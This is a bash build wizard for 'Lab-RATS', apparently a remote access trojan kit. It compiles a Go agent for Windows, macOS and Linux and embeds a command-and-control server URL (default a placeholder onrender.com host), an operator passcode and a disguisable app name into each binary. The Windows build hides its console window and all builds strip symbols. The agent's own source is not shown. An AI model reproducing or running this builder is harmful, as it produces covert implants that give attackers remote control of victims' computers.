#!/bin/bash

#################################################
#                   Lab-RATS                    #
#                                               #
#      Desktop Agent Builder - Linux/Mac        #
#                v1.6.0 Hardened                #
#                                               #
#             Developed by: K4N3CO              #
#################################################

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
CYAN='\033[0;36m'
WHITE='\033[1;37m'
NC='\033[0m' # No Color

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
CONFIG_FILE="$SCRIPT_DIR/.build_config.txt"

# Default Values
DEFAULT_URL="https://your-c2-server.onrender.com"
DEFAULT_PASS="admin1337"
DEFAULT_NAME="labrats-agent"

# Load saved preferences if available
if [ -f "$CONFIG_FILE" ]; then
    SAVED_URL=$(grep "^C2_URL=" "$CONFIG_FILE" | cut -d'=' -f2- || true)
    SAVED_PASS=$(grep "^C2_PASS=" "$CONFIG_FILE" | cut -d'=' -f2- || true)
    SAVED_NAME=$(grep "^AGENT_NAME=" "$CONFIG_FILE" | cut -d'=' -f2- || true)
    if [ -n "$SAVED_URL" ]; then DEFAULT_URL="$SAVED_URL"; fi
    if [ -n "$SAVED_PASS" ]; then DEFAULT_PASS="$SAVED_PASS"; fi
    if [ -n "$SAVED_NAME" ]; then DEFAULT_NAME="$SAVED_NAME"; fi
fi

C2_URL="$1"
C2_PASS="$2"
AGENT_NAME="$3"
TARGET_PLATFORM="all"

print_banner() {
    clear 2>/dev/null || true
    echo -e "${CYAN}"
    cat << 'EOF'
 ┌───────────────────────────────────────────────────────────────────────┐
 │                      _                       __                       │
 │                    /    \                 /      \                    │
 │                   /      \              /          \                  │
 │                  |       |Oo          o|            |                 │
 │                  \    \  |OOOo......oOO|   /        |                 │
 │                   \    \\OOOOOOOOOOOOOOO\//        /                  │
 │                     \ _o\OOOOOOOOOOOOOOOO//. ___ /                    │
 │                       OOOOOOOOOOOOOOOOOOOOOOOo.                       │
 │                      OO'* `OOOOOOOOOO'*  `OOOOO                       │
 │                      OO.   OOOOOOOOO'    .OOOOO                       │
 │                      OOOooOOOOOOOOOooooOOOOOO'                        │
 │                       "OOOOOOOOOOOOOOOOOOOO"                          │
 │                --------`OOOOOOOOOOOOOOOO"---------                    │
 │                          "OOOOOOOOOOO"_                               │
 │                             (____)                                    │
 │                                                                       │
 │    ██╗      █████╗ ██████╗         ██████╗  █████╗ ████████╗██████╗   │
 │    ██║     ██╔══██╗██╔══██╗        ██╔══██╗██╔══██╗╚══██╔══╝██╔═══╝   │
 │    ██║     ███████║██████╔╝ █████╗ ██████╔╝███████║   ██║   ██████╗   │
 │    ██║     ██╔══██║██╔══██╗ ╚════╝ ██╔══██╗██╔══██║   ██║   ╚════█║   │
 │    ███████╗██║  ██║██████╔╝        ██║  ██║██║  ██║   ██║   ██████║   │
 │    ╚══════╝╚═╝  ╚═╝╚═════╝         ╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   ╚═════╝   │
 │                                                                       │
 │     ---------> Desktop Agent Builder | v1.6.0 Hardened <---------     │
 │                                                                       │
 │ The one's who MIND don't matter... The one's who MATTER don't mind... │
 │                         DEVELOPED BY K4N3CO                           │
 │                               © 2026                                  │
 └───────────────────────────────────────────────────────────────────────┘
EOF
    echo -e "${NC}"
}

# Fast command line build if arguments supplied
if [ -n "$C2_URL" ]; then
    C2_URL=$(echo "$C2_URL" | sed 's/\/*$//')
    if [ -z "$C2_PASS" ]; then C2_PASS="$DEFAULT_PASS"; fi
    if [ -z "$AGENT_NAME" ]; then AGENT_NAME="$DEFAULT_NAME"; fi
else
    # Interactive Wizard Mode
    C2_URL="$DEFAULT_URL"
    C2_PASS="$DEFAULT_PASS"
    AGENT_NAME="$DEFAULT_NAME"

    while true; do
        print_banner
        echo -e "${CYAN} ┌────────────── CURRENT AGENT BUILD CONFIGURATION ──────────────┐${NC}"
        echo -e " │ ${YELLOW}[1] C2 Webhook URL    :${NC} ${WHITE}${C2_URL}${NC}"
        echo -e " │ ${YELLOW}[2] Operator Passcode :${NC} ${WHITE}${C2_PASS}${NC}"
        echo -e " │ ${YELLOW}[3] Agent App Name    :${NC} ${GREEN}${AGENT_NAME}${NC}"
        echo -e " │ ${YELLOW}[4] Target OS         :${NC} ${PURPLE}${TARGET_PLATFORM^^}${NC}"
        echo -e "${CYAN} └───────────────────────────────────────────────────────────────┘${NC}"
        echo ""
        echo -e " ${GREEN}[5] ⚡ START COMPILATION BUILD${NC}"
        echo -e " ${RED}[0] Exit${NC}"
        echo ""
        read -p "Select option [1-5]: " CHOICE

        case "$CHOICE" in
            1)
                read -p "[?] Enter C2 Webhook URL [default: $C2_URL]: " IN_URL
                if [ -n "$IN_URL" ]; then C2_URL=$(echo "$IN_URL" | sed 's/\/*$//'); fi
                ;;
            2)
                read -p "[?] Enter C2 Operator Passcode [default: $C2_PASS]: " IN_PASS
                if [ -n "$IN_PASS" ]; then C2_PASS="$IN_PASS"; fi
                ;;
            3)
                read -p "[?] Enter Custom Agent App Name [default: $AGENT_NAME]: " IN_NAME
                if [ -n "$IN_NAME" ]; then AGENT_NAME="$IN_NAME"; fi
                ;;
            4)
                echo ""
                echo -e "${CYAN}[*] Select Target Operating System:${NC}"
                echo -e " ${WHITE}1) All Platforms (Windows / macOS ARM64 / macOS Intel / Linux)${NC}"
                echo -e " ${WHITE}2) Windows x64 (.exe)${NC}"
                echo -e " ${WHITE}3) macOS ARM64 (Apple Silicon M1/M2/M3/M4)${NC}"
                echo -e " ${WHITE}4) macOS Intel (x86_64)${NC}"
                echo -e " ${WHITE}5) Linux x64${NC}"
                read -p "Option [1-5]: " OS_CHOICE
                case "$OS_CHOICE" in
                    1) TARGET_PLATFORM="all" ;;
                    2) TARGET_PLATFORM="windows" ;;
                    3) TARGET_PLATFORM="mac-arm64" ;;
                    4) TARGET_PLATFORM="mac-intel" ;;
                    5) TARGET_PLATFORM="linux" ;;
                esac
                ;;
            5)
                break
                ;;
            0)
                echo -e "${RED}[!] Exiting build wizard.${NC}"
                exit 0
                ;;
            *)
                echo -e "${RED}[!] Invalid option.${NC}"
                sleep 1
                ;;
        esac
    done
fi

# Save configuration for next time
cat << EOF > "$CONFIG_FILE"
C2_URL=$C2_URL
C2_PASS=$C2_PASS
AGENT_NAME=$AGENT_NAME
EOF

SAFE_NAME=$(echo "$AGENT_NAME" | tr ' ' '_')

# Clean output dist directory
rm -rf "$SCRIPT_DIR/dist"
mkdir -p "$SCRIPT_DIR/dist"

print_banner
echo -e "${GREEN}[+] Baking C2 Webhook into Binary   : ${C2_URL}${NC}"
echo -e "${GREEN}[+] Baking C2 Passcode into Binary  : ${C2_PASS}${NC}"
echo -e "${GREEN}[+] Baking Custom App Name          : ${AGENT_NAME}${NC}"
echo -e "${CYAN}─────────────────────────────────────────────────────────────────${NC}"

compile_win() {
    echo -e "${YELLOW}[1/4] Compiling Windows x64 binary...${NC}"
    GOOS=windows GOARCH=amd64 go build -ldflags="-H windowsgui -s -w -X main.c2ServerURL=${C2_URL} -X main.c2Passcode=${C2_PASS} -X main.appName=${SAFE_NAME}" -o "dist/${SAFE_NAME}.exe" main.go
}

compile_mac_arm() {
    echo -e "${YELLOW}[2/4] Compiling macOS ARM64 binary...${NC}"
    GOOS=darwin GOARCH=arm64 go build -ldflags="-s -w -X main.c2ServerURL=${C2_URL} -X main.c2Passcode=${C2_PASS} -X main.appName=${SAFE_NAME}" -o "dist/${SAFE_NAME}" main.go
}

compile_mac_intel() {
    echo -e "${YELLOW}[3/4] Compiling macOS x64 binary...${NC}"
    GOOS=darwin GOARCH=amd64 go build -ldflags="-s -w -X main.c2ServerURL=${C2_URL} -X main.c2Passcode=${C2_PASS} -X main.appName=${SAFE_NAME}" -o "dist/${SAFE_NAME}_mac_intel" main.go
}

compile_linux() {
    echo -e "${YELLOW}[4/4] Compiling Linux x64 binary...${NC}"
    GOOS=linux GOARCH=amd64 go build -ldflags="-s -w -X main.c2ServerURL=${C2_URL} -X main.c2Passcode=${C2_PASS} -X main.appName=${SAFE_NAME}" -o "dist/${SAFE_NAME}_linux_x64" main.go
}

case "$TARGET_PLATFORM" in
    windows) compile_win ;;
    mac-arm64) compile_mac_arm ;;
    mac-intel) compile_mac_intel ;;
    linux) compile_linux ;;
    *)
        compile_win
        compile_mac_arm
        compile_mac_intel
        compile_linux
        ;;
esac

echo -e "${CYAN}─────────────────────────────────────────────────────────────────${NC}"
echo -e "${GREEN}[✓] SUCCESS: Desktop Agent Binaries Ready in desktop-agent/dist/:${NC}"
ls -lh "$SCRIPT_DIR/dist/"
echo -e "${CYAN}─────────────────────────────────────────────────────────────────${NC}"
